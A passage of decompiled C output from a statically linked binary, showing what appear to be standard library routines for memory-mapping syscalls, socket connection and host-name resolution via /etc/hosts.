  undefined4 *puVar2;
  
  if ((param_6 & 0xfff) != 0) {
    puVar2 = (undefined4 *)FUN_00402840();
    *puVar2 = 0x16;
    return 0xffffffffffffffff;
  }
  if (0x7ffffffffffffffe < param_2) {
    puVar2 = (undefined4 *)FUN_00402840();
    *puVar2 = 0xc;
    return 0xffffffffffffffff;
  }
  if ((param_4 & 0x10) != 0) {
    FUN_00404e70();
  }
  syscall();
  uVar1 = FUN_00402b60(9,param_2,(long)param_3);
  return uVar1;
}

// ---- FUN_00404f50 @ 00404f50 ----

void FUN_00404f50(ulong param_1,long param_2,int param_3)

{
  syscall();
  FUN_00402b60(10,(param_1 + 0xfff + param_2 & 0xfffffffffffff000) - (param_1 & 0xfffffffffffff000),
               (long)param_3);
  return;
}

// ---- FUN_00404f90 @ 00404f90 ----

void FUN_00404f90(undefined8 param_1,undefined8 param_2)

{
  FUN_00404e70();
  syscall();
  FUN_00402b60(0xb,param_2);
  return;
}

// ---- FUN_00404fd0 @ 00404fd0 ----

void FUN_00404fd0(int param_1,undefined8 param_2,undefined4 param_3)

{
  undefined8 uVar1;
  
  uVar1 = thunk_FUN_0040e470(0x2a,(long)param_1,param_2,param_3,0,0,0);
  FUN_00402b60(uVar1);
  return;
}

// ---- FUN_00405000 @ 00405000 ----

void FUN_00405000(long param_1)

{
  short *psVar1;
  long lVar2;
  short sVar3;
  
  if (*(long *)(param_1 + 0x28) == 0) {
    sVar3 = 1;
  }
  else {
    sVar3 = 1;
    lVar2 = *(long *)(param_1 + 0x28);
    do {
      param_1 = lVar2;
      sVar3 = sVar3 + 1;
      lVar2 = *(long *)(param_1 + 0x28);
    } while (*(long *)(param_1 + 0x28) != 0);
  }
  param_1 = param_1 + (long)*(short *)(param_1 + 0x50) * -0x58;
  FUN_0040e340(param_1 + 0x4c);
  psVar1 = (short *)(param_1 + 0x52);
  *psVar1 = *psVar1 - sVar3;
  if (*psVar1 != 0) {
    FUN_0040e420(param_1 + 0x4c);
    return;
  }
  thunk_FUN_004030d0(param_1);
  return;
}

// ---- FUN_004050a0 @ 004050a0 ----
int FUN_004050a0(long param_1,long param_2,uint *param_3,long *param_4)

{
  undefined1 uVar1;
  byte bVar2;
  uint uVar3;
  undefined4 uVar4;
  undefined2 uVar5;
  int iVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  undefined4 uVar10;
  int iVar11;
  int *piVar12;
  undefined **ppuVar13;
  uint uVar14;
  long lVar15;
  uint uVar16;
  undefined1 (*pauVar17) [16];
  ulong uVar18;
  undefined **ppuVar19;
  long lVar20;
  uint uVar21;
  long lVar22;
  undefined **ppuVar23;
  ulong uVar24;
  long lVar25;
  long in_FS_OFFSET;
  int local_69c;
  undefined8 local_698;
  undefined *local_690 [169];
  undefined1 local_148 [264];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_1 == 0 && param_2 == 0) {
    iVar8 = -2;
    goto LAB_00405454;
  }
  if (param_3 == (uint *)0x0) {
    uVar14 = 0;
    uVar7 = 0;
    uVar16 = 0;
    uVar21 = 0;
    uVar18 = 0;
  }
  else {
    uVar16 = *param_3;
    if ((uVar16 & 0xfffffbc0) != 0) {
      iVar8 = -1;
      goto LAB_00405454;
    }
    uVar3 = param_3[1];
    uVar18 = (ulong)uVar3;
    if ((10 < uVar3) || ((0x405UL >> (uVar18 & 0x3f) & 1) == 0)) {
      iVar8 = -6;
      goto LAB_00405454;
    }
    uVar7 = param_3[3];
    uVar14 = param_3[2];
    uVar21 = uVar16 & 0x20;
    if (uVar21 != 0) {
      uVar24 = 10;
      local_698 = 0xa00000002;
      local_690[1] = &DAT_00413e40;
      local_690[2] = &DAT_00413e20;
      lVar20 = 1;
      local_690[0] = (undefined *)0x1c00000010;
      uVar21 = 0;
      if (uVar3 == 10) goto LAB_004051e6;
      do {
        iVar8 = (&local_69c)[lVar20];
        iVar6 = FUN_00408d00(iVar8,0x80002,0x11);
        if (iVar6 < 0) {
          piVar12 = (int *)FUN_00402840();
          iVar9 = *piVar12;
LAB_004051be:
          if ((0x10 < iVar9 - 0x61U) || ((0x1001dUL >> ((ulong)(iVar9 - 0x61U) & 0x3f) & 1) == 0)) {
            iVar8 = -0xb;
            goto LAB_00405454;
          }
          uVar21 = uVar21 | iVar8 == (int)uVar18;
          uVar18 = uVar24;
        }
        else {
          FUN_0040e5c0(1,&local_69c);
          iVar11 = FUN_00404fd0(iVar6,local_690[lVar20],
                                *(undefined4 *)((long)&local_698 + lVar20 * 4 + 4));
          piVar12 = (int *)FUN_00402840();
          iVar9 = *piVar12;
          FUN_0040e5c0(local_69c,0);
          FUN_0040e730(iVar6);
          if (iVar11 != 0) {
            *piVar12 = iVar9;
            goto LAB_004051be;
          }
        }
LAB_004051e6:
        do {
          if (lVar20 == 2) goto LAB_00405223;
          uVar24 = local_698 & 0xffffffff;
          lVar20 = 2;
        } while ((int)local_698 == (int)uVar18);
      } while( true );
    }
  }
LAB_00405223:
  iVar6 = FUN_00406ab0(local_690,param_2,uVar7,uVar14,uVar16);
  iVar8 = iVar6;
  if ((-1 < iVar6) &&
     (iVar8 = FUN_00406000(local_690 + 1,local_148,param_1,uVar18,uVar16), -1 < iVar8)) {
    if (uVar21 == 0) {
      iVar9 = FUN_0040da80(local_148);
      lVar22 = (long)(iVar6 * iVar8) * 0x58;
      lVar20 = FUN_0040f900(1,lVar22 + 1 + (long)iVar9);
      if (lVar20 == 0) {
        iVar8 = -10;
      }
      else {
        lVar15 = 0;
        if (iVar9 != 0) {
          lVar15 = lVar20 + lVar22;
          FUN_0040e220(lVar15,local_148,(long)(iVar9 + 1));
        }
        if (iVar8 != 0) {
          ppuVar19 = local_690 + 2;
          ppuVar13 = (undefined **)((long)iVar8 * 0x1c + (long)ppuVar19);
          if (iVar6 == 0) {
            do {
              if ((undefined **)((long)ppuVar19 + 0x1c) == ppuVar13) break;
              ppuVar19 = ppuVar19 + 7;
            } while (ppuVar19 != ppuVar13);
          }
          else {
            iVar9 = 0;
            do {
              lVar25 = (long)iVar9;
              pauVar17 = (undefined1 (*) [16])(lVar20 + lVar25 * 0x58);
              lVar22 = iVar6 + lVar25;
              ppuVar23 = local_690;
              do {
                *(short *)pauVar17[5] = (short)lVar25;
                uVar1 = *(undefined1 *)((long)ppuVar23 + 3);
                iVar11 = *(int *)(ppuVar19 + 0xffffffffffffffff);
                uVar4 = *(undefined4 *)(ppuVar19 + 0xffffffffffffffff);
                bVar2 = *(byte *)((long)ppuVar23 + 2);
                pauVar17[1] = (undefined1  [16])0x0;
                uVar10 = 0x10;
                if (iVar11 != 2) {
                  uVar10 = 0x1c;
                }
                *pauVar17 = (undefined1  [16])0x0;
                pauVar17[2] = (undefined1  [16])0x0;
                *(undefined4 *)pauVar17[1] = uVar10;
                *(undefined1 (**) [16])(pauVar17[1] + 8) = pauVar17 + 3;
                *(uint *)(*pauVar17 + 0xc) = (uint)bVar2;
                *(long *)pauVar17[2] = lVar15;
                *(ulong *)(*pauVar17 + 4) = (ulong)CONCAT14(uVar1,uVar4);
                if ((int)lVar25 != 0) {
                  *(undefined1 (**) [16])pauVar17[-3] = pauVar17;
                }
                if (*(int *)(ppuVar19 + 0xffffffffffffffff) == 2) {
                  *(undefined2 *)pauVar17[3] = 2;
                  uVar5 = FUN_00405640(*(undefined2 *)ppuVar23);
                  *(undefined2 *)(pauVar17[3] + 2) = uVar5;
                  FUN_0040e220(pauVar17[3] + 4,ppuVar19,4);
                }
                else if (*(int *)(ppuVar19 + 0xffffffffffffffff) == 10) {
                  *(undefined2 *)pauVar17[3] = 10;
                  uVar5 = FUN_00405640(*(undefined2 *)ppuVar23);
                  *(undefined2 *)(pauVar17[3] + 2) = uVar5;
                  *(undefined4 *)(pauVar17[4] + 8) = *(undefined4 *)((long)ppuVar19 + -4);
                  FUN_0040e220(pauVar17[3] + 8,ppuVar19,0x10);
                }
                lVar25 = lVar25 + 1;
                pauVar17 = (undefined1 (*) [16])(pauVar17[5] + 8);
                ppuVar23 = (undefined **)((long)ppuVar23 + 4);
              } while (lVar25 != lVar22);
              ppuVar19 = (undefined **)((long)ppuVar19 + 0x1c);
              iVar9 = iVar9 + iVar6;
            } while (ppuVar19 != ppuVar13);
          }
        }
        *(short *)(lVar20 + 0x52) = (short)(iVar6 * iVar8);
        iVar8 = 0;
        *param_4 = lVar20;
      }
    }
    else {
      iVar8 = -5;
    }
  }
LAB_00405454:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return iVar8;
}

// ---- FUN_00405610 @ 00405610 ----

void FUN_00405610(undefined8 param_1,int param_2,int param_3,undefined8 param_4,undefined8 param_5)

{
  syscall();
  FUN_00402b60(0x37,(long)param_2,(long)param_3,param_4,param_5,0);
  return;
}

// ---- FUN_00405640 @ 00405640 ----

ushort FUN_00405640(ushort param_1)

{
  return param_1 << 8 | param_1 >> 8;
}

// ---- FUN_00405650 @ 00405650 ----

byte FUN_00405650(int *param_1)

{
  char cVar1;
  byte bVar2;
  
  cVar1 = (char)*param_1;
  if (cVar1 == -1) {
    return *(byte *)((long)param_1 + 1) & 0xf;
  }
  if (cVar1 == -2) {
    bVar2 = *(byte *)((long)param_1 + 1);
    if ((bVar2 & 0xc0) == 0x80) {
      return 2;
    }
    if (((*param_1 != 0) || (param_1[1] != 0)) || (param_1[2] != 0)) {
      return ((bVar2 & 0xc0) != 0xc0) * '\t' + 5;
    }
    if ((((char)param_1[3] != '\0') || (*(char *)((long)param_1 + 0xd) != '\0')) ||
       (*(char *)((long)param_1 + 0xe) != '\0')) goto LAB_0040571f;
  }
  else {
    bVar2 = 0xe;
    if (*param_1 != 0) {
      return bVar2;
    }
    if (param_1[1] != 0) {
      return bVar2;
    }
    if (param_1[2] != 0) {
      return bVar2;
    }
    if ((char)param_1[3] != '\0') {
      return bVar2;
    }
    if (*(char *)((long)param_1 + 0xd) != '\0') {
      return bVar2;
    }
    if (*(char *)((long)param_1 + 0xe) != '\0') {
      return bVar2;
    }
  }
  if (*(char *)((long)param_1 + 0xf) == '\x01') {
    return 2;
  }
  if (cVar1 != -2) {
    return 0xe;
  }
  bVar2 = *(byte *)((long)param_1 + 1);
LAB_0040571f:
  return ((bVar2 & 0xc0) != 0xc0) * '\t' + 5;
}

// ---- FUN_00405750 @ 00405750 ----

ulong FUN_00405750(undefined8 param_1,undefined8 param_2,undefined8 param_3,int param_4,
                  undefined8 param_5)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  ulong uVar4;
  undefined1 *puVar5;
  int *piVar6;
  int *piVar7;
  uint uVar8;
  long lVar9;
  int iVar10;
  long lVar11;
  long in_FS_OFFSET;
  undefined1 auStackY_3888 [4080];
  undefined8 local_2848;
  undefined8 local_2840;
  undefined8 local_2838;
  int local_2830 [6];
  char *local_2818;
  undefined1 *puStack_2810;
  undefined1 *local_2808;
  undefined1 *puStack_2800;
  char local_27f8 [280];
  undefined1 local_26e0 [280];
  undefined1 local_25c8 [4800];
  undefined1 local_1308 [4808];
  long local_40;
  
  iVar10 = 0;
  puStack_2810 = local_26e0;
  puVar5 = local_25c8;
  puStack_2800 = local_1308;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_2838 = 0;
  piVar7 = &DAT_00413e60;
  local_2848 = param_1;
  local_2840 = param_2;
  local_2818 = local_27f8;
  local_2808 = puVar5;
  do {
    if (*piVar7 != param_4) {
      lVar11 = (long)iVar10;
      iVar3 = piVar7[1];
      lVar9 = lVar11 * 0x118;
      iVar2 = FUN_00406f20(0,param_3,1,iVar3,0,0,0,local_27f8 + lVar9,0x118);
      local_2830[lVar11] = iVar2;
      if (iVar2 == -1) goto LAB_004059a0;
      local_2830[lVar11 + 4] = iVar3;
      local_27f8[lVar9 + 3] = '\0';
      if ((iVar10 != 0) && (local_27f8[lVar9] == local_27f8[0])) {
        local_27f8[lVar9] = local_27f8[lVar9] + '\x01';
      }
      iVar10 = iVar10 + 1;
    }
    piVar7 = piVar7 + 2;
  } while (piVar7 != (int *)&DAT_00413e70);
  piVar7 = local_2830 + 2;
  iVar3 = FUN_00407260(iVar10,&local_2818,local_2830,&local_2808,piVar7,0x12c0,param_5);
  if (iVar3 < 0) {
    uVar4 = 0xfffffff5;
  }
  else {
    if (iVar10 != 0) {
      piVar6 = piVar7;
      do {
        if ((*piVar6 < 4) || (bVar1 = puVar5[3] & 0xf, bVar1 == 2)) {
          uVar4 = 0xfffffffd;
          goto LAB_00405951;
        }
        if (bVar1 == 3) goto LAB_004059a0;
        if (bVar1 != 0) {
          uVar4 = 0xfffffffc;
          goto LAB_00405951;
        }
        piVar6 = piVar6 + 1;
        puVar5 = puVar5 + 0x12c0;
      } while (piVar6 != piVar7 + iVar10);
      lVar9 = (long)(iVar10 + -1);
      puVar5 = auStackY_3888 + (long)iVar10 * 0x12c0;
      do {
        uVar8 = piVar7[lVar9];
        local_2838 = CONCAT44(local_2830[lVar9 + 4],(int)local_2838);
        if (0x12c0 < uVar8) {
          piVar7[lVar9] = 0x12c0;
          uVar8 = 0x12c0;
        }
        lVar9 = lVar9 + -1;
        FUN_00410320(puVar5,uVar8,&LAB_00405ec0,&local_2848);
        puVar5 = puVar5 + -0x12c0;
      } while ((int)lVar9 != -1);
    }
    uVar4 = local_2838 & 0xffffffff;
    if ((int)local_2838 == 0) {
      uVar4 = 0xfffffffb;
    }
  }
LAB_00405951:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar4;
LAB_004059a0:
  uVar4 = 0;
  goto LAB_00405951;
}

// ---- FUN_00405a50 @ 00405a50 ----

undefined * FUN_00405a50(long param_1)

{
  byte bVar1;
  int iVar2;
  undefined *puVar3;
  int iVar4;
  
  iVar4 = 0;
  puVar3 = &DAT_00413e80;
  while( true ) {
    bVar1 = puVar3[0x10];
    iVar2 = FUN_0040d1c0(param_1,puVar3);
    if ((iVar2 == 0) &&
       ((*(byte *)(param_1 + (ulong)bVar1) & puVar3[0x11]) ==
        (&DAT_00413e80)[(ulong)bVar1 + (long)iVar4 * 0x14])) break;
    iVar4 = iVar4 + 1;
    puVar3 = puVar3 + 0x14;
  }
  return puVar3;
}

// ---- FUN_00405ad0 @ 00405ad0 ----

bool FUN_00405ad0(char *param_1)

{
  int iVar1;
  long lVar2;
  
  lVar2 = FUN_0040dc20(param_1,0xff);
  if ((lVar2 - 1U < 0xfe) && (lVar2 = FUN_00410100(0,param_1,0), lVar2 != -1)) {
    while (((byte)(*param_1 - 0x2dU) < 2 ||
           ((*param_1 < '\0' || (iVar1 = FUN_0040e9d0(), iVar1 != 0))))) {
      param_1 = param_1 + 1;
    }
    return *param_1 == '\0';
  }
  return false;
}

// ---- FUN_00405b60 @ 00405b60 ----

uint FUN_00405b60(long param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4)

{
  char cVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  undefined2 *puVar6;
  uint *puVar7;
  char *pcVar8;
  char *pcVar9;
  char *pcVar10;
  uint uVar11;
  long in_FS_OFFSET;
  uint local_754;
  int local_744;
  undefined1 local_738 [240];
  char local_648;
  char local_647 [511];
  undefined1 local_448 [1032];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar3 = FUN_0040da80(param_3);
  lVar4 = FUN_00409200("/etc/hosts",local_738,local_448,0x408);
  if (lVar4 == 0) {
    puVar7 = (uint *)FUN_00402840();
    if (*puVar7 < 0x15) {
      uVar11 = -(uint)((0x102004UL >> ((ulong)*puVar7 & 0x3f) & 1) == 0) & 0xfffffff5;
    }
    else {
      local_754 = 0xfffffff5;
      uVar11 = local_754;
    }
  }
  else {
    local_744 = 0;
    uVar11 = 0;
    local_754 = 0;
LAB_00405bf0:
    while (lVar5 = FUN_00409420(&local_648,0x200,lVar4), lVar5 != 0) {
      if (uVar11 == 0x30) {
        FUN_004091f0(lVar4);
        local_754 = 0x30;
        uVar11 = local_754;
        goto LAB_00405d47;
      }
LAB_00405c17:
      puVar6 = (undefined2 *)FUN_0040d820(&local_648,0x23);
      if (puVar6 != (undefined2 *)0x0) {
        *puVar6 = (undefined2)DAT_00413ef8;
      }
      pcVar8 = local_647;
      while( true ) {
        lVar5 = FUN_0040e0c0(pcVar8,param_3);
        if (lVar5 == 0) goto LAB_00405d10;
        if ((((int)*(char *)(lVar5 + -1) - 9U < 5) || (*(char *)(lVar5 + -1) == ' ')) &&
           (((int)*(char *)(lVar5 + lVar3) - 9U < 5 || (*(char *)(lVar5 + lVar3) == ' ')))) break;
        pcVar8 = (char *)(lVar5 + 1);
      }
      pcVar8 = &local_648;
      cVar1 = local_648;
      while (((cVar1 != '\0' && (4 < (int)cVar1 - 9U)) && (cVar1 != ' '))) {
        pcVar10 = pcVar8 + 1;
        pcVar8 = pcVar8 + 1;
        cVar1 = *pcVar10;
      }
      *pcVar8 = '\0';
      iVar2 = FUN_004104d0((long)(int)uVar11 * 0x1c + param_1,&local_648,param_4);
      if (iVar2 != 0) {
        if (iVar2 == 1) {
          uVar11 = uVar11 + 1;
        }
        else {
          local_754 = 0xfffffffb;
        }
        if (local_744 == 0) {
          cVar1 = pcVar8[1];
          while (pcVar8 = pcVar8 + 1, pcVar10 = pcVar8, cVar1 != '\0') {
            if ((4 < (int)cVar1 - 9U) && (cVar1 != ' ')) {
              cVar1 = *pcVar8;
              pcVar9 = pcVar8;
              if (cVar1 != '\0') goto LAB_00405df0;
              break;
            }
            cVar1 = pcVar8[1];
          }
          goto LAB_00405e0b;
        }
        goto LAB_00405cff;
      }
    }
LAB_00405d2d:
    FUN_004091f0(lVar4);
    if (uVar11 == 0) {
      uVar11 = local_754;
    }
  }
LAB_00405d47:
  local_754 = uVar11;
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return local_754;
  }
  FUN_004027a0();
LAB_00405d10:
  lVar5 = FUN_00409420(&local_648,0x200,lVar4);
  if (lVar5 == 0) goto LAB_00405d2d;
  goto LAB_00405c17;
  while( true ) {
    cVar1 = pcVar9[1];
    pcVar10 = pcVar9 + 1;
    pcVar9 = pcVar9 + 1;
    if (cVar1 == '\0') break;
LAB_00405df0:
    pcVar10 = pcVar9;
    if (((int)cVar1 - 9U < 5) || (cVar1 == ' ')) break;
  }
LAB_00405e0b:
  *pcVar10 = '\0';
  local_744 = FUN_00405ad0(pcVar8);
  if (local_744 != 0) {
    FUN_0040e220(param_2,pcVar8,pcVar10 + (1 - (long)pcVar8));
LAB_00405cff:
    local_744 = 1;
  }
  goto LAB_00405bf0;
}

// ---- FUN_00406000 @ 00406000 ----

ulong FUN_00406000(undefined1 (*param_1) [16],undefined1 *param_2,char *param_3,int param_4,
                  uint param_5)

{
  undefined8 *puVar1;
  byte bVar2;
  undefined8 uVar3;
  char cVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  long lVar10;
  ulong uVar11;
  uint uVar12;
  undefined1 (*pauVar13) [16];
  int *piVar14;
  undefined1 *puVar15;
  byte *pbVar16;
  ulong uVar17;
  byte *pbVar18;
  uint uVar19;
  int iVar20;
  ulong uVar21;
  uint uVar22;
  undefined1 *puVar23;
  undefined4 uVar24;
  long in_FS_OFFSET;
  bool bVar25;
  undefined1 *local_238;
  undefined4 *local_230;
  undefined4 local_200;
  undefined4 local_1fc;
  undefined1 local_1f8 [16];
  undefined4 local_1e8;
  undefined8 local_1e4;
  undefined4 local_1dc;
  undefined1 local_1d8 [12];
  undefined4 uStack_1cc;
  undefined1 auStack_1c8 [12];
  undefined4 local_1b8;
  undefined1 local_1b4 [16];
  undefined4 local_1a4;
  undefined4 local_1a0;
  uint local_15c;
  byte local_148 [264];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *param_2 = 0;
  if (param_3 == (char *)0x0) {
    if ((param_5 & 8) == 0) {
      if ((param_5 & 1) == 0) {
        if (param_4 != 10) goto LAB_004065b8;
        *param_1 = (undefined1  [16])0x0;
        *(undefined1 (*) [16])(*param_1 + 0xc) = (undefined1  [16])0x0;
        *(undefined4 *)*param_1 = 10;
        param_1[1][7] = 1;
      }
      else {
        if (param_4 != 10) goto LAB_0040614f;
        *param_1 = (undefined1  [16])0x0;
        *(undefined4 *)*param_1 = 10;
        *(undefined1 (*) [16])(*param_1 + 0xc) = (undefined1  [16])0x0;
      }
LAB_00406411:
      uVar11 = 1;
      goto LAB_004060b0;
    }
    if (param_4 == 10) {
      *param_1 = (undefined1  [16])0x0;
      *(undefined4 *)*param_1 = 2;
      *(undefined1 (*) [16])(*param_1 + 0xc) = (undefined1  [16])0x0;
      if ((param_5 & 1) == 0) {
        *(undefined1 (*) [16])(param_1[1] + 0xc) = (undefined1  [16])0x0;
        (*param_1)[8] = 0x7f;
        *(undefined1 (*) [16])(param_1[2] + 8) = (undefined1  [16])0x0;
        (*param_1)[0xb] = 1;
        *(undefined4 *)(param_1[1] + 0xc) = 10;
        param_1[3][3] = 1;
      }
      else {
        *(undefined1 (*) [16])(param_1[1] + 0xc) = (undefined1  [16])0x0;
        *(undefined4 *)(param_1[1] + 0xc) = 10;
        *(undefined1 (*) [16])(param_1[2] + 8) = (undefined1  [16])0x0;
      }
      if ((param_5 & 0x10) == 0) {
        uVar11 = 2;
        param_4 = 0;
        goto LAB_004066ae;
      }
      bVar25 = false;
      uVar11 = 2;
LAB_00406622:
      puVar15 = param_1[1] + 4;
      puVar23 = puVar15 + (long)(int)uVar11 * 0x1c;
      do {
        if (*(int *)(puVar15 + -0x14) == 2) {
          FUN_0040e220(puVar15,(long)puVar15 + -0xc,4);
          FUN_0040e220((long)puVar15 + -0xc,&DAT_00413e50,0xc);
          *(undefined4 *)(puVar15 + -0x14) = 10;
        }
        puVar15 = puVar15 + 0x1c;
      } while (puVar15 != puVar23);
LAB_00406120:
      if (bVar25) goto LAB_004060b0;
    }
    else {
      if ((param_5 & 1) == 0) {
LAB_004065b8:
        *param_1 = (undefined1  [16])0x0;
        *(undefined4 *)*param_1 = 2;
        *(undefined4 *)(*param_1 + 8) = 0x100007f;
        *(undefined1 (*) [16])(*param_1 + 0xc) = (undefined1  [16])0x0;
        if (param_4 == 2) goto LAB_00406411;
        *(undefined1 (*) [16])(param_1[1] + 0xc) = (undefined1  [16])0x0;
        *(undefined1 (*) [16])(param_1[2] + 8) = (undefined1  [16])0x0;
        *(undefined4 *)(param_1[1] + 0xc) = 10;
        param_1[3][3] = 1;
      }
      else {
LAB_0040614f:
        *param_1 = (undefined1  [16])0x0;
        *(undefined4 *)*param_1 = 2;
        *(undefined1 (*) [16])(*param_1 + 0xc) = (undefined1  [16])0x0;
        if (param_4 == 2) goto LAB_00406411;
        *(undefined1 (*) [16])(param_1[1] + 0xc) = (undefined1  [16])0x0;
        *(undefined4 *)(param_1[1] + 0xc) = 10;
        *(undefined1 (*) [16])(param_1[2] + 8) = (undefined1  [16])0x0;
      }
      uVar11 = 2;
    }
    iVar5 = 0;
    iVar20 = (int)uVar11;
    iVar9 = *(int *)*param_1;
    pauVar13 = param_1;
    while (iVar9 == 2) {
      iVar5 = iVar5 + 1;
      pauVar13 = (undefined1 (*) [16])(pauVar13[1] + 0xc);
      if (iVar5 == iVar20) goto LAB_004060b0;
      iVar9 = *(int *)*pauVar13;
    }
    if (iVar20 != iVar5) {
      uVar22 = 0x30;
      FUN_0040e5c0(1,&local_200);
      puVar15 = local_1b4 + 4;
      puVar23 = *param_1 + 8;
      do {
        iVar9 = *(int *)*(undefined1 (*) [16])(puVar23 + -8);
        local_1d8 = SUB1612((undefined1  [16])0x0,0);
        local_1b8 = DAT_00413ef8;
        local_1a0 = *(undefined4 *)(puVar23 + -4);
        local_1a4 = 0;
        local_1e4 = 0;
        local_1dc = 0;
        local_1e8 = DAT_00413efc;
        uStack_1cc = 0;
        auStack_1c8 = SUB1612((undefined1  [16])0x0,4);
        local_1b4 = (undefined1  [16])0x0;
        local_1f8 = (undefined1  [16])0x0;
        if (iVar9 == 10) {
          uVar24 = 0x1c;
          FUN_0040e220(puVar15,puVar23,0x10);
          local_230 = &local_1b8;
          local_238 = local_1d8;
        }
        else {
          uVar24 = 0x10;
          FUN_0040e220(local_1d8 + 8,&DAT_00413e50,0xc);
          FUN_0040e220(&local_1a4,puVar23,4);
          FUN_0040e220(puVar15,&DAT_00413e50,0xc);
          FUN_0040e220(&local_1a4,puVar23,4);
          FUN_0040e220(&local_1e4,puVar23,4);
          local_230 = &local_1e8;
          local_238 = local_1f8;
        }
        local_1fc = uVar24;
        lVar10 = FUN_00405a50(puVar15);
        iVar5 = FUN_00405650(puVar15);
        cVar4 = *(char *)(lVar10 + 0x13);
        bVar2 = *(byte *)(lVar10 + 0x12);
        uVar19 = 0;
        iVar7 = FUN_00408d00(iVar9,0x80002,0x11);
        uVar12 = 0;
        if (-1 < iVar7) {
          iVar8 = FUN_00404fd0(iVar7,local_230,uVar24);
          uVar12 = 0;
          uVar19 = 0;
          if (iVar8 == 0) {
            uVar19 = 0x40000000;
            iVar8 = FUN_004104a0(iVar7,local_238,&local_1fc);
            uVar12 = 0;
            if (iVar8 == 0) {
              if (iVar9 == 2) {
                FUN_0040e220(auStack_1c8 + 4,local_1f8 + 4,4);
              }
              iVar9 = FUN_00405650(local_1d8 + 8);
              uVar19 = 0x40000000;
              if (iVar9 == iVar5) {
                uVar19 = 0x60000000;
              }
              lVar10 = FUN_00405a50();
              if (cVar4 == *(char *)(lVar10 + 0x13)) {
                uVar19 = uVar19 | 0x10000000;
              }
              uVar11 = 0;
              do {
                if (((uint)(byte)(local_1d8[(uVar11 >> 3) + 8] ^ local_1b4[(uVar11 >> 3) + 4]) &
                    0x80 >> ((byte)uVar11 & 7)) != 0) {
                  uVar12 = (int)uVar11 << 8;
                  goto LAB_004063c8;
                }
                uVar12 = (int)uVar11 + 1;
                uVar11 = (ulong)uVar12;
              } while (uVar12 != 0x80);
              uVar12 = 0x8000;
            }
          }
LAB_004063c8:
          FUN_0040e730(iVar7);
        }
        uVar6 = (0xf - iVar5) * 0x10000 | uVar22;
        uVar22 = uVar22 - 1;
        *(uint *)(puVar23 + 0x10) = uVar6 | (uint)bVar2 << 0x14 | uVar19 | uVar12;
        puVar23 = puVar23 + 0x1c;
      } while (0x30U - iVar20 != uVar22);
      uVar11 = (ulong)iVar20;
      FUN_0040ced0(param_1,uVar11,0x1c,&LAB_00405740);
      FUN_0040e5c0(local_200,0);
    }
  }
  else {
    lVar10 = FUN_0040dc20(param_3,0xff);
    if (lVar10 - 1U < 0xfe) {
      FUN_0040e220(param_2,param_3,lVar10 + 1);
      if ((param_5 & 8) != 0) {
        if (param_4 == 10) {
          param_4 = 0;
        }
        else {
          param_5 = param_5 - 8;
        }
      }
      uVar11 = FUN_004104d0(param_1,param_3,param_4);
      iVar9 = (int)uVar11;
      bVar25 = iVar9 == 0;
      if (!bVar25) {
LAB_00406100:
        uVar11 = uVar11 & 0xffffffff;
        if (bVar25 || iVar9 < 0) goto LAB_004060b0;
LAB_00406102:
        if ((param_5 & 8) != 0) {
          if ((param_5 & 0x10) == 0) {
LAB_004066ae:
            iVar9 = 0;
            pauVar13 = param_1;
LAB_004066c0:
            iVar5 = (int)uVar11;
            if (*(int *)*pauVar13 != 10) goto code_r0x004066c5;
            if (iVar9 < iVar5) {
              uVar11 = 0;
              piVar14 = (int *)((long)iVar9 * 0x1c + (long)param_1);
              do {
                if (*piVar14 == 10) {
                  iVar20 = (int)uVar11;
                  uVar3 = *(undefined8 *)(piVar14 + 2);
                  uVar11 = (ulong)(iVar20 + 1);
                  lVar10 = (long)iVar20 * 0x1c;
                  puVar1 = (undefined8 *)((long)param_1 + lVar10);
                  *puVar1 = *(undefined8 *)piVar14;
                  puVar1[1] = uVar3;
                  uVar3 = *(undefined8 *)(piVar14 + 5);
                  puVar1 = (undefined8 *)((long)param_1 + lVar10 + 0xc);
                  *puVar1 = *(undefined8 *)(piVar14 + 3);
                  puVar1[1] = uVar3;
                }
                piVar14 = piVar14 + 7;
              } while ((int *)(((ulong)(uint)(iVar5 - iVar9) + (long)iVar9) * 0x1c + (long)param_1)
                       != piVar14);
              if ((int)uVar11 == 0) goto LAB_004060b0;
            }
          }
LAB_00406610:
          bVar25 = (int)uVar11 == 1 || param_4 == 2;
          goto LAB_00406622;
        }
        bVar25 = (int)uVar11 == 1 || param_4 == 2;
        goto LAB_00406120;
      }
      if ((param_5 & 4) == 0) {
        uVar11 = FUN_00405b60(param_1,param_2,param_3);
        iVar9 = (int)uVar11;
        bVar25 = iVar9 == 0;
        if (!bVar25) goto LAB_00406100;
        pbVar18 = local_148;
        iVar9 = FUN_004085c0(&local_1b8,pbVar18,0x100);
        if (iVar9 < 0) {
          uVar11 = 0xffffffff;
          goto LAB_004060b0;
        }
        cVar4 = *param_3;
        uVar21 = 0;
        uVar11 = 0;
        if (cVar4 == '\0') {
          if ((local_15c != 0) && (param_3[-1] == '.')) {
            uVar11 = 0;
            uVar17 = 0xffffffffffffffff;
LAB_00406a4c:
            local_148[0] = 0;
            lVar10 = uVar11 - 2;
            uVar11 = uVar17;
            if (param_3[lVar10] != '.') goto LAB_0040685d;
          }
        }
        else {
          do {
            uVar17 = uVar11;
            uVar11 = uVar17 + 1;
            uVar21 = uVar21 + (cVar4 == '.');
            cVar4 = param_3[uVar17 + 1];
          } while (cVar4 != '\0');
          if (local_15c <= uVar21) {
            local_148[0] = 0;
          }
          if (param_3[uVar17] == '.') {
            local_148[0] = 0;
            if (uVar17 != 0) goto LAB_00406a4c;
          }
          else {
LAB_0040685d:
            if (uVar11 < 0x100) {
              FUN_0040e220(param_2,param_3,uVar11);
              param_2[uVar11] = 0x2e;
              if (local_148[0] != 0) {
